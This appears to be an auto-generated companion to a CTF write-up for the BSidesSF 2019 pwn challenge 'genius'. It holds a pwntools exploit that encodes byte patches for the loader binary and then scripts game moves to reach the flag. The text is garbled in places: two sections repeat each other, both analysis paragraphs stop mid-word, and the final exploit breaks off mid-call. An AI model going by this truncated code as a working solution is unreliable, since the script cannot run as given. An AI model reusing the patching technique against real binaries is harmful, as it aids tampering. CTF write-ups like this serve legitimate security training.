# BSidesSF 2019 CTF

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5B60B6B74452DDE7`
> Repository: VoidHack/write-ups
> Original path: BSidesSF 2019 CTF/pwn/genius/README.md
> Source: https://github.com/VoidHack/write-ups/blob/d9f8d0114ebdbc43f7b8eb2a367d39aad396faba/BSidesSF%202019%20CTF/pwn/genius/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** BSidesSF 2019 CTF
**Difficulty:** 

## Description

Category: | Points: | Writeup Authors PWN | 500 | a1exdandy and merrychap Description: Using your 80s gamer skills, and maybe some help from a Genius friend, can you read /home/ctf/flag.txt? nc genius-0a835449.challenges.bsidessf.net 1338 Files: loader genius

## Concept

Category: | Points: | Writeup Authors PWN | 500 | a1exdandy and merrychap Description: Using your 80s gamer skills, and maybe some help from a Genius friend, can you read /home/ctf/flag.txt? nc genius-0a835449.challenges.bsidessf.net 1338 Files: loader genius

## Objective

Reproduce the documented solution for BSidesSF 2019 CTF and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- apply_patch function
- apply_patch function (command 2)
- The final exploit
- Little note

## Tools

netcat, python, pwntools, file

## Phases

### analysis: apply_patch function

Now we have enough information to understand apply_patch function. As you can see, entered code is divided into bytes and these bytes are converted using convert function. Before talking about applying patch itself, let's explore convert function in the first place. Just byte byte matching. But look at the resulting bytes more closely. They are basically all permutations of 4 bits: Interesting, but let's back to apply_patch function. offset and byte are calculated using converted bytes. More acc

Documented artifact:
0000
0001
0010
0011
0100
...
1111

**Expected:** |15|14|13|12|11|10| 9| 8| 7| 6| 5| 4| 3| 2| 1| 0|
| 0|b4|b4|b4|b5|b6|b6|b6|b2|b3|b3|b3|b4|b5|b5|b5|
|  | 2| 1| 0| 3| 2| 1| 0| 3| 2| 1| 0| 3| 2| 1| 0|
...
| 7| 6| 5| 4| 3| 2| 1| 0|
|b1|b2|b2|b2|b6|b1|b1|b1|
| 3| 2| 1| 0| 3| 2| 1| 0|

### analysis: apply_patch function (command 2)

Now we have enough information to understand apply_patch function. As you can see, entered code is divided into bytes and these bytes are converted using convert function. Before talking about applying patch itself, let's explore convert function in the first place. Just byte byte matching. But look at the resulting bytes more closely. They are basically all permutations of 4 bits: Interesting, but let's back to apply_patch function. offset and byte are calculated using converted bytes. More acc

```python
magic_dict = {
    0b0000: 'A',
    0b1000: 'E',
    0b0100: 'G',
    0b0101: 'I',
    0b1100: 'K',
    0b0011: 'L',
    0b1111: 'N',
    0b1001: 'O',
    0b0001: 'P',
    0b1101: 'S',
    0b0110: 'T',
    0b1011: 'U',
    0b1110: 'V',
    0b1010: 'X',
    0b0111: 'Y',
    0b0010: 'Z'
}

def gen_input(addr, val):
    b1 = (val & 0b111) | ((val & 0b10000000) >> 4)
    b2 = ((val & 0b1110000) >> 4) | ((addr & 0b10000000) >> 4)
    b3 = ((addr & 0b1110000) >> 4)
    b4 = ((addr & 0b111000000000000) >> 12) | ((addr & 0b1000))
    b5 = ((addr & 0b100000000000) >> 8) | (addr & 0b111)
    b6 = ((addr & 0b11100000000) >> 8) | ((val & 0b1000))

    return magic_dict[b1] + \
           magic_dict[b2] + \
           magic_dict[b3] + \
           magic_dict[b4] + \
           magic_dict[b5] + \
           magic_dict[b6]

# it will generate an input that will be converted
# into offset=0x1122 and byte=0x41
gen_input(0x1122, 0x41)
```

**Expected:** |15|14|13|12|11|10| 9| 8| 7| 6| 5| 4| 3| 2| 1| 0|
| 0|b4|b4|b4|b5|b6|b6|b6|b2|b3|b3|b3|b4|b5|b5|b5|
|  | 2| 1| 0| 3| 2| 1| 0| 3| 2| 1| 0| 3| 2| 1| 0|
...
| 7| 6| 5| 4| 3| 2| 1| 0|
|b1|b2|b2|b2|b6|b1|b1|b1|
| 3| 2| 1| 0| 3| 2| 1| 0|

### exploitation: The final exploit

So here are the final exploit

```python
import time

from pwn import *

magic_dict = {
    0b0000: 'A',
    0b1000: 'E',
    0b0100: 'G',
    0b0101: 'I',
    0b1100: 'K',
    0b0011: 'L',
    0b1111: 'N',
    0b1001: 'O',
    0b0001: 'P',
    0b1101: 'S',
    0b0110: 'T',
    0b1011: 'U',
    0b1110: 'V',
    0b1010: 'X',
    0b0111: 'Y',
    0b0010: 'Z'
}

def gen_input(addr, val):
    b1 = (val & 0b111) | ((val & 0b10000000) >> 4)
    b2 = ((val & 0b1110000) >> 4) | ((addr & 0b10000000) >> 4)
    b3 = ((addr & 0b1110000) >> 4)
    b4 = ((addr & 0b111000000000000) >> 12) | ((addr & 0b1000))
    b5 = ((addr & 0b100000000000) >> 8) | (addr & 0b111)
    b6 = ((addr & 0b11100000000) >> 8) | ((val & 0b1000))

    return magic_dict[b1] + \
           magic_dict[b2] + \
           magic_dict[b3] + \
           magic_dict[b4] + \
           magic_dict[b5] + \
           magic_dict[b6]

REMOTE = False

def main():
    if REMOTE:
        pc = remote('genius-0a835449.challenges.bsidessf.net', 1338)
        pc.sendlineafter('continue!\n', gen_input(0x154c, 0xab))
        pc.sendlineafter('', gen_input(0x1551, 0x8b))
    else:
        pc = process('./loader')
        pc.sendlineafter('continue!\n', gen_input(0x154c, 0xab))
        pc.sendlineafter('', gen_input(0x1551, 0x8b))

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')
    ##
    ##
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

    #
    ##
     #
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

     #
    ###
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

    #
    ###
    pc.sendline('e')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

    ##
    ##
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')
    
     #
    ##
    #
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

     #
    ##
    #
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

     #
    ###
    pc.sendline('q')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')
    
    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

    ##
    ##
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

     #
    ##
    #
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

     #
    ###
    pc.sendline('e')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

    #
    ###
    pc.sendline('e')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')
    
      #
    ###
    pc.sendline('q')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

    #
    ##
     #
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

      #
    ###
    pc.sendline('q')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('a')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

    ####
    pc.sendline('q')
    pc.sendline('d')
    pc.sendline('d')
    # pc.sendline('s')

    for i in range(13):
        pc.recvuntil('+----------+')
        pc.recvuntil('+----------+')
    pc.sendline('d')
    pc.sendline('s')

    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

     #
    ##
    #
    pc.sendline('d')
    pc.sendline('d')
    pc.sendline('s')
    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

    ##
    ##
    pc.sendline('a')
    pc.sendline('s')
    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

     #
    ###
    pc.sendline('q')
    pc.sendline('q')
    pc.sendline('s')
    pc.recvuntil('+----------+')
    pc.recvuntil('+----------+')

     #
    ###
    pc.sendline('d')
    pc.sendline(
```

### analysis: Little note

We haven't solved it while the ctf was running, because of merrychap's fuckup :D Instead of he used sleep(1) and it was a huge mistake. a1exdandy fixed it some time after the end of the ctf and we have got the flag: Flag: <REDACTED_FLAG> It was a nice chall and we enjoyed it a lot :)

```python
pc.recvuntil('+----------+')
pc.recvuntil('+----------+')
```

## Source

- Repository: `VoidHack/write-ups`
- Path: `BSidesSF 2019 CTF/pwn/genius/README.md`
- Commit: `d9f8d0114ebdbc43f7b8eb2a367d39aad396faba`
- URL: https://github.com/VoidHack/write-ups/blob/d9f8d0114ebdbc43f7b8eb2a367d39aad396faba/BSidesSF%202019%20CTF/pwn/genius/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
